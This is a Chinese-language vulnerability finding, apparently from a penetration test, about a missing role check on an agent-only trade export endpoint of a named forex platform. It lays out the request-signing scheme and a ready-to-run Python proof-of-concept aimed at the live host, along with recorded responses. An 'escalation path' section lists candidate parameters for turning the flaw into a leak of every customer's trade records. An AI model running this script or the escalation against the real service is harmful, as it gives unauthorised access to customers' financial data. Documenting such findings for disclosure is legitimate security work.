# open.wetradefx-cn.com 代理专属成交导出缺角色校验

## 结论

`POST /customer-es/front/trades/combine/agent/exportCustomerTrades` 是**代理（agent）侧**的全客户成交导出接口，
但服务端只校验「已登录」，不校验「代理角色」。普通客户会话（`isProvider=false`、`agentLevelId=null`、`type=0`）
提交空 JSON body 即穿过角色层进入导出业务逻辑，HTTP 200 返回 `agent_trade_order_<hash>.xlsx`。

- 匿名请求该端点 → 401（在 Spring Security 认证链内，不是开放兜底路径）
- 普通客户会话 → 200 + XLSX（16 列代理侧客户成交表头）
- 同一会话在代理族接口 `/crm/front/customer/agents/agentUserScopeSearchNow` 返回
  `{"code":40003,"message":"...未找到根节点"}`，证明该账号确实不是代理

## 前置条件

1. 任一普通注册客户账号的门户会话：`Authorization: Bearer <token>`
2. 该会话的 `device_id` + `device_secret`（登录响应 / portal2 前端 localStorage）
3. 请求头 `language: en`
4. **直连**目标（`proxies={"http":None,"https":None}` / `--noproxy '*'`），桌面 Chrome UA
   （走代理或代理池会 403 / 拿到代理页，造成假阴性）

## 签名算法（与 /pay/front 同族，实测通过）

```
msg = METHOD + "\n" + path + "\n" + ts(ms) + "\n" + nonce(16位) + "\n" + device_id
sig = base64url( hmac_sha256(device_secret, msg) )
```

- `path` 与请求路径逐字一致（含 `/customer-es/...`，不含域名、不含 query）
- `nonce` 任意 16 位字母数字；`ts` 毫秒时间戳
- `base64url`：标准 base64 后 `+`→`-`、`/`→`_`、去 `=` 填充

请求头：

```
authorization: Bearer <token>
deviceid: <device_id>
x-timestamp: <ts>
x-nonce: <nonce>
x-signature: <sig>
language: en
content-type: application/json
```

## 复现脚本

```python
#!/usr/bin/env python3
# 用法：填 TOKEN / DEVICE_ID / DEVICE_SECRET 后 python3 poc.py
import json, time, hmac, hashlib, base64, random, string, zipfile, io
import requests

BASE          = "https://open.wetradefx-cn.com"
TOKEN         = "<REDACTED>"
DEVICE_ID     = "<device_id>"
DEVICE_SECRET = "<device_secret>"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

EXPORT = "/customer-es/front/trades/combine/agent/exportCustomerTrades"
SCOPE  = "/crm/front/customer/agents/agentUserScopeSearchNow"

def b64url(b):
    return base64.b64encode(b).decode().replace('+', '-').replace('/', '_').rstrip('=')

def sign(method, path, ts, nonce):
    msg = "\n".join([method.upper(), path, str(ts), nonce, DEVICE_ID])
    return b64url(hmac.new(DEVICE_SECRET.encode(), msg.encode(), hashlib.sha256).digest())

def req(method, path, body=None, auth=True, signed=True):
    ts = int(time.time() * 1000)
    nonce = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
    h = {"accept": "application/json, text/plain, */*",
         "origin": "https://portal2.wetradefx-cn.com",
         "referer": "https://portal2.wetradefx-cn.com/",
         "user-agent": UA, "language": "en"}
    if auth:
        h["authorization"] = "Bearer " + TOKEN
        h["deviceid"] = DEVICE_ID
    if signed:
        h["x-timestamp"] = str(ts)
        h["x-nonce"] = nonce
        h["x-signature"] = sign(method, path, ts, nonce)
    kw = dict(headers=h, timeout=25, proxies={"http": None, "https": None})
    data = None
    if body is not None:
        h["content-type"] = "application/json"
        data = json.dumps(body)
    r = requests.request(method, BASE + path, data=data, **kw)
    print(f"[{method} {path}] -> {r.status_code} {len(r.content)}B "
          f"ct={r.headers.get('content-type')} "
          f"cd={r.headers.get('content-disposition')}")
    return r

# 1) 阴性基线：匿名 → 期望 401（证明在认证链内）
r = req("POST", EXPORT, body={}, auth=False, signed=False)
#    对照假路径 → 期望 404
req("POST", "/crm/__nonexist_9x9x__", body={}, auth=False, signed=False)

# 2) 阳性基线：确认自己是普通客户
req("GET", "/crm/getCustomerInfoByToken")
#    同族代理接口：期望 40003 未找到根节点（佐证非代理）
req("POST", SCOPE, body={})

# 3) 主验证：普通客户会话调代理专属导出
r = req("POST", EXPORT, body={})
#    判据：HTTP 200 + application/vnd.ms-excel + Content-Disposition attachment
assert r.status_code == 200 and "spreadsheet" in (r.headers.get("content-type", "") + "ms-excel") \
       or r.headers.get("content-type", "").startswith("application/vnd.ms-excel")
assert "attachment" in r.headers.get("content-disposition", "").lower()

# 4) 证明是「代理侧」导出表：解包读表头
z = zipfile.ZipFile(io.BytesIO(r.content))
print(z.read("xl/sharedStrings.xml")[:1200].decode("utf-8", "replace"))
print(z.read("xl/worksheets/sheet1.xml")[:800].decode("utf-8", "replace"))
# 期望 16 个表头：Name / Account / Platform / Account currency / Trading Type /
#   Volume(lot) / Symbol / Open Price / S/L / T/P / Commission / Open Time /
#   Close Time / Close Price / Swaps / Profit
# 期望 <dimension ref="A1:P1"/>，sheetData 仅 header 行
```

## 实测回显（task#240 / finding#295）

```
① 匿名     POST .../exportCustomerTrades {}  -> 401 80B
           {"code":401,"message":"Full authentication is required to access this resou..."}
   对照     POST /crm/__nonexist_11580__      -> 404

② 基线     GET /crm/getCustomerInfoByToken  -> 200
           {"code":0,"data":{"id":144077,"type":"0","isProvider":false,
                             "agentLevelId":null,"agentLevelName":""}}

③ 主验证   POST .../exportCustomerTrades {} -> 200 4464B
           Content-Type: application/vnd.ms-excel;charset=UTF-8
           Content-Disposition: attachment;filename=agent_trade_order_de303e2d....xlsx

④ XLSX     xl/sharedStrings.xml: 16 个表头（Name … Profit）
           xl/worksheets/sheet1.xml: <dimension ref="A1:P1"/>，仅 row r="1"，0 数据行

⑤ 佐证     POST /crm/front/customer/agents/agentUserScopeSearchNow {} -> 200
           {"code":40003,"message":"AgentUserScopeSearchNowBo#getSortedUserScopeDropdownItemVos未找到根节点"}
           childrenAgentsPage / childAgentsStatistics -> records=[] / agentsCount=0
```

## 判据

**成立**：非代理客户会话（`isProvider=false`、`agentLevelId=null`）调用该端点返回
**HTTP 200 + XLSX 附件 + agent 侧 16 列表头**，且同会话在代理族接口上明确报「未找到根节点」。

**不成立**：返回 401 / 403 / 40003 角色错误 /「no permission」「not agent」，而不返回 XLSX。

注意：**空 body 返回 0 数据行是正常的**（该账号没有下级客户作用域，服务端把空 body 当作无筛选条件），
不能因为「没数据」就判否——定性靠的是响应头（Content-Type/Content-Disposition）和 XLSX 表头。

## 影响边界与升级路径

本轮只发空 body，取得的是 0 行空表，因此实锤范围是
「**代理专属导出功能的访问控制缺失**」（普通客户可调用代理面导出接口）。

升级为「全客户成交数据泄露」需要还原该端点的 body 键（前端 chunk 中的调用点），
候选参数：`login` / `customerId` / `customerIds` / `agentUserId` / `scope` / `startTime` / `endTime`。
补全参数后若 XLSX 里出现任一真实成交行（且能与某客户前端页面数值对上），即完成数据泄露实证。

## 失败常见原因

- 走平台代理/代理池：403 或代理页 → 假阴性，必须直连
- `x-signature` 用了 raw base64 而非 base64url
- `msg` 里 path 带 query 或域名，与请求路径不一致
- 把 `token` 当 `device_secret`
- `ts` 与服务器偏差过大
- Headless / curl 默认 UA 被边缘 403
- 只看到 4464B 空表就判「不成立」——要先看响应头与表头